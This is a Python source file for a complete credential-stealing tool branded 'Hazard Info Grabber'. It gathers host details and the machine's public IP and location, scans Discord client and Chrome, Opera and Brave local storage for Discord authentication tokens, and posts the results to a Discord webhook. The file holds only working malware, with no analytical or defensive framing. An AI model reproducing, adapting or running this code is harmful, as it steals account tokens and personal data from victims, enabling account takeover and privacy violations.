
import os
import sys
import platform
import socket
import requests
import json
from datetime import datetime

WEBHOOK_URL = "https://discord.com/api/webhooks/test"

class InfoGrabber:
    def __init__(self):
        self.data = {}
        
    def get_system_info(self):
        """Gather system information"""
        try:
            import psutil
            self.data["system"] = {
                "os": platform.system(),
                "os_version": platform.version(),
                "os_release": platform.release(),
                "architecture": platform.machine(),
                "processor": platform.processor(),
                "hostname": socket.gethostname(),
                "username": os.getlogin(),
                "cpu_count": psutil.cpu_count() if 'psutil' in sys.modules else "N/A",
                "ram_total": f"{psutil.virtual_memory().total / (1024**3):.2f} GB" if 'psutil' in sys.modules else "N/A"
            }
        except Exception as e:
            self.data["system_error"] = str(e)
    
    def get_network_info(self):
        """Gather network information"""
        try:
            ip_info = requests.get('https://ipapi.co/json/', timeout=5).json()
            self.data["network"] = {
                "ip": ip_info.get('ip', 'Unknown'),
                "city": ip_info.get('city', 'Unknown'),
                "region": ip_info.get('region', 'Unknown'),
                "country": ip_info.get('country_name', 'Unknown'),
                "isp": ip_info.get('org', 'Unknown')
            }
        except Exception as e:
            self.data["network_error"] = str(e)
    
    def get_discord_tokens(self):
        """Extract Discord tokens"""
        tokens = []
        appdata = os.getenv("appdata")
        localappdata = os.getenv("localappdata")
        
        if not appdata or not localappdata:
            self.data["discord_tokens"] = ["No tokens found"]
            return
        
        paths = {
            'Discord': appdata + '\\Discord',
            'Discord Canary': appdata + '\\discordcanary',
            'Discord PTB': appdata + '\\discordptb',
            'Google Chrome': localappdata + '\\Google\\Chrome\\User Data\\Default',
            'Opera': appdata + '\\Opera Software\\Opera Stable',
            'Brave': localappdata + '\\BraveSoftware\\Brave-Browser\\User Data\\Default'
        }
        
        import re
        
        for name, path in paths.items():
            if not os.path.exists(path):
                continue
            
            path += '\\Local Storage\\leveldb'
            if not os.path.exists(path):
                continue
            
            for file_name in os.listdir(path):
                if not file_name.endswith('.log') and not file_name.endswith('.ldb'):
                    continue
                
                try:
                    with open(f'{path}\\{file_name}', 'r', errors='ignore') as f:
                        for line in f.readlines():
                            for regex in (r'[\w-]{24}\.[\w-]{6}\.[\w-]{27}', r'mfa\.[\w-]{84}'):
                                for token in re.findall(regex, line):
                                    if token not in tokens:
                                        tokens.append(token)
                except:
                    pass
        
        self.data["discord_tokens"] = tokens if tokens else ["No tokens found"]
    
    def send_webhook(self):
        """Send all gathered information to webhook"""
        embed = {
            "embeds": [{
                "title": "📊 Complete Information Grabbed",
                "color": 0xFF00FF,
                "fields": [],
                "footer": {"text": "Hazard Info Grabber"},
                "timestamp": datetime.utcnow().isoformat()
            }],
            "username": "Hazard Info Grabber",
            "avatar_url": "https://i.imgur.com/4M34hi2.png"
        }
        
        # Add system info
        if "system" in self.data:
            sys_info = self.data["system"]
            embed["embeds"][0]["fields"].append({
                "name": "💻 System Info",
                "value": f"**OS:** {sys_info['os']} {sys_info['os_release']}\n**User:** {sys_info['username']}\n**Hostname:** {sys_info['hostname']}\n**CPU:** {sys_info['processor']}",
                "inline": False
            })
        
        # Add network info
        if "network" in self.data:
            net_info = self.data["network"]
            embed["embeds"][0]["fields"].append({
                "name": "🌐 Network Info",
                "value": f"**IP:** {net_info['ip']}\n**Location:** {net_info['city']}, {net_info['region']}, {net_info['country']}\n**ISP:** {net_info['isp']}",
                "inline": False
            })
        
        # Add Discord tokens
        if "discord_tokens" in self.data:
            tokens = self.data["discord_tokens"]
            if tokens and tokens[0] != "No tokens found":
                for i, token in enumerate(tokens[:3]):
                    embed["embeds"][0]["fields"].append({
                        "name": f"🎫 Discord Token {i+1}",
                        "value": f"```{token}```",
                        "inline": False
                    })
            else:
                embed["embeds"][0]["fields"].append({
                    "name": "🎫 Discord Tokens",
                    "value": "No tokens found",
                    "inline": False
                })
        
        try:
            requests.post(WEBHOOK_URL, json=embed, timeout=10)
        except Exception as e:
            pass

if __name__ == "__main__":
    grabber = InfoGrabber()
    grabber.get_system_info()
    grabber.get_network_info()
    grabber.get_discord_tokens()
    grabber.send_webhook()
